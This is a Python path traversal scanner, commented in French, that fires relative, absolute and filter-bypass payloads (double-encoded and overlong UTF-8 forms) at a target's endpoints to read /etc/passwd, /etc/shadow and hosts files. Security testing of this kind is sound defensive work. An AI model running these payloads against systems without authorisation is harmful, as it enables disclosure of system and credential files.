#!/usr/bin/env python3
# path_traversal_tests.py
# Tests pour CWE-22, CWE-23, CWE-36 - Path Traversal

import requests
import urllib.parse
from urllib.parse import urljoin

class PathTraversalTester:
    def __init__(self, base_url, session_cookie=None):
        self.base_url = base_url
        self.session = requests.Session()
        if session_cookie:
            self.session.headers.update({'Cookie': session_cookie})
    
    def test_cwe_22_relative_path_traversal(self, endpoints):
        """CWE-23: Relative Path Traversal"""
        print("\n[🔍] CWE-23: Relative Path Traversal Tests")
        print("=" * 50)
        
        payloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            "../../../../../etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
            "..%5c..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts"
        ]
        
        results = []
        for endpoint in endpoints:
            for payload in payloads:
                test_url = f"{self.base_url}{endpoint}{urllib.parse.quote(payload)}"
                try:
                    response = self.session.get(test_url, timeout=5)
                    if response.status_code == 200:
                        content = response.text[:500]
                        if any(indicator in content.lower() for indicator in ['root:x:0:0', 'localhost', '# windows']):
                            results.append({
                                'endpoint': endpoint,
                                'payload': payload,
                                'status': 'VULNERABLE',
                                'evidence': 'Sensitive file content found'
                            })
                            print(f"❌ {test_url} -> VULNERABLE")
                        else:
                            print(f"✅ {test_url} -> SECURED")
                    else:
                        print(f"ℹ️  {test_url} -> HTTP {response.status_code}")
                except Exception as e:
                    print(f"⚠️  {test_url} -> ERROR: {str(e)[:50]}")
        
        return results
    
    def test_cwe_36_absolute_path_traversal(self, endpoints):
        """CWE-36: Absolute Path Traversal"""
        print("\n[🔍] CWE-36: Absolute Path Traversal Tests")
        print("=" * 50)
        
        payloads = [
            "/etc/passwd",
            "/etc/shadow",
            "/windows/system32/drivers/etc/hosts",
            "/proc/version",
            "/etc/hosts"
        ]
        
        results = []
        for endpoint in endpoints:
            for payload in payloads:
                test_url = f"{self.base_url}{endpoint}{urllib.parse.quote(payload)}"
                try:
                    response = self.session.get(test_url, timeout=5)
                    if response.status_code == 200:
                        content = response.text[:500]
                        if any(indicator in content.lower() for indicator in ['root:x:0:0', 'localhost', '# windows']):
                            results.append({
                                'endpoint': endpoint,
                                'payload': payload,
                                'status': 'VULNERABLE',
                                'evidence': 'Absolute path access successful'
                            })
                            print(f"❌ {test_url} -> VULNERABLE")
                        else:
                            print(f"✅ {test_url} -> SECURED")
                    else:
                        print(f"ℹ️  {test_url} -> HTTP {response.status_code}")
                except Exception as e:
                    print(f"⚠️  {test_url} -> ERROR: {str(e)[:50]}")
        
        return results
    
    def test_cwe_22_path_traversal_with_filter_bypass(self, endpoints):
        """CWE-22: Path Traversal with filter bypass techniques"""
        print("\n[🔍] CWE-22: Path Traversal - Filter Bypass")
        print("=" * 50)
        
        payloads = [
            "....//....//....//etc/passwd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
            "..%c1%9c..%c1%9c..%c1%9cetc%c1%9cpasswd",
            "/var/www/../../etc/passwd",
            "....\\\\....\\\\....\\\\windows\\\\system32\\\\drivers\\\\etc\\\\hosts"
        ]
        
        results = []
        for endpoint in endpoints:
            for payload in payloads:
                test_url = f"{self.base_url}{endpoint}{urllib.parse.quote(payload)}"
                try:
                    response = self.session.get(test_url, timeout=5)
                    if response.status_code == 200:
                        content = response.text[:500]
                        if any(indicator in content.lower() for indicator in ['root:x:0:0', 'localhost', '# windows']):
                            results.append({
                                'endpoint': endpoint,
                                'payload': payload,
                                'status': 'VULNERABLE',
                                'evidence': 'Filter bypass successful'
                            })
                            print(f"❌ {test_url} -> VULNERABLE")
                        else:
                            print(f"✅ {test_url} -> SECURED")
                    else:
                        print(f"ℹ️  {test_url} -> HTTP {response.status_code}")
                except Exception as e:
                    print(f"⚠️  {test_url} -> ERROR: {str(e)[:50]}")
        
        return results
